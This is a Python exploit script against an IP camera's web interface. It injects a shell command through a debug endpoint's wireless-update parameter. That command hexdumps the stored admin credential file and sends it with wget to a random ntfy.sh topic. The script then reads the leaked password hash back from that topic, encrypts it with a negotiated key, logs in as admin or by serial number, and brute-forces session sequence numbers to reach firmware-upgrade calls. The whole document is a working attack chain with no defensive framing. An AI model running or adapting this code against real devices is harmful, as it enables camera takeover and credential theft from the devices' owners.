import sys, time, re, uuid, json, hashlib
import requests
from Crypto.Cipher import DES
import mipc

def inject(ip, port, cmd):
    url = "http://%s:%d/ccm/ccm_debug_m.js?hfrom_handle=1&" % (ip, port) + mipc.obj_2_url(
        {"password": "x", "method": "update_wireless", "args": [cmd], "start": 0, "counts": 10, "size": 1024}, "&")
    return requests.get(url, timeout=12).text

def get_sn(ip, port):
    r = requests.get("http://%s:%d/ccm/ccm_info_get.js?hfrom_handle=1" % (ip, port), timeout=6)
    m = re.search(r'sn:"([^"]+)"', r.text)
    return m.group(1) if m else None

def ntfy_read(topic, wait=20):
    end = time.time() + wait
    while time.time() < end:
        try:
            r = requests.get("http://ntfy.sh/%s/json?poll=1" % topic, timeout=8)
            for ln in r.text.splitlines():
                if not ln.strip():
                    continue
                j = json.loads(ln)
                if j.get("event") == "message" and j.get("message"):
                    return j["message"]
        except Exception:
            pass
        time.sleep(1.5)
    return None

def main(ip, port):
    sn = get_sn(ip, port)
    print("sn", sn, flush=True)
    if not sn:
        return
    topic = "mipc" + uuid.uuid4().hex[:14]
    cmd = (";X=$(hexdump -v -e '1/1 \"%02x\"' /mnt/mtd/ipc_data/dps/cacs/61646d696e02);"
           "wget -q -O- \"http://ntfy.sh/" + topic + "/publish?message=$X\";#")
    print("inject...", flush=True)
    try:
        print(inject(ip, port, cmd)[:120], flush=True)
    except Exception as e:
        print("inject err", type(e).__name__, flush=True)
    msg = ntfy_read(topic, 25)
    print("msg", msg[:200] if msg else None, flush=True)
    if not msg:
        return
    hexs = re.sub(r"[^0-9a-fA-F]", "", msg)
    raw = bytes.fromhex(hexs[:174]) if len(hexs) >= 32 else b""
    i = raw.find(b"AutoAdd")
    md5 = raw[i - 16:i] if i >= 16 else raw[-16:]
    print("md5", md5.hex(), flush=True)

    c = mipc.Cam(ip)
    if port != 80:
        c.base = "http://%s:%d" % (ip, port)
    c.dh(tries=3)
    key = hashlib.md5(c.share_key.encode()).digest()[:8]
    enc = DES.new(key, DES.MODE_CBC, iv=b"\x00" * 8).encrypt(md5).hex()
    ok = False
    for user in (sn, "admin"):
        for seq in (1, 2, 3):
            nid = mipc.make_nid(seq, c.lid, c.share_key, 2)
            r = c.call("cacs_login_req", {"lid": c.lid, "nid": nid, "user": user, "pass": enc,
                                          "session_req": 1, "param": [{"name": "spv", "value": "v1"}]})
            d = r["data"]
            if d.get("result") == "":
                c.sid = d.get("sid"); c.seq = d.get("seq"); c.user = user; ok = True
                break
            print("fail", user, d.get("result"), flush=True)
        if ok:
            break
    print("login", ok, flush=True)
    if not ok:
        return

    def call_auto(typ, data2):
        base = c.seq
        for jump in [0, 1, 2, 3, 5, 10, 50, 200, 1000, 3000]:
            for off in range(6):
                seq = base + jump + off
                dd = dict(data2)
                dd["sess"] = {"nid": mipc.make_nid(seq, c.sid, c.share_key, 0), "sn": sn}
                try:
                    r = c.call(typ, dd)
                except Exception:
                    continue
                ret = r.get("data", {}).get("ret", {})
                if ret.get("code") == "":
                    c.seq = seq
                    return r
                if ret.get("sub") != "InvalidSession":
                    return r
        return None

    r = call_auto("ccm_upgrade_get", {"check": 1, "lang": "en"})
    if r:
        d = r.get("data", {})
        print("CUR", d.get("_cur_ver"), "VALID", d.get("_valid_ver"), "OS", d.get("os_ver"),
              "LIST", d.get("valid_ver"), flush=True)
    else:
        print("upgrade query failed", flush=True)

if __name__ == "__main__":
    main(sys.argv[1], int(sys.argv[2]) if len(sys.argv) > 2 else 80)
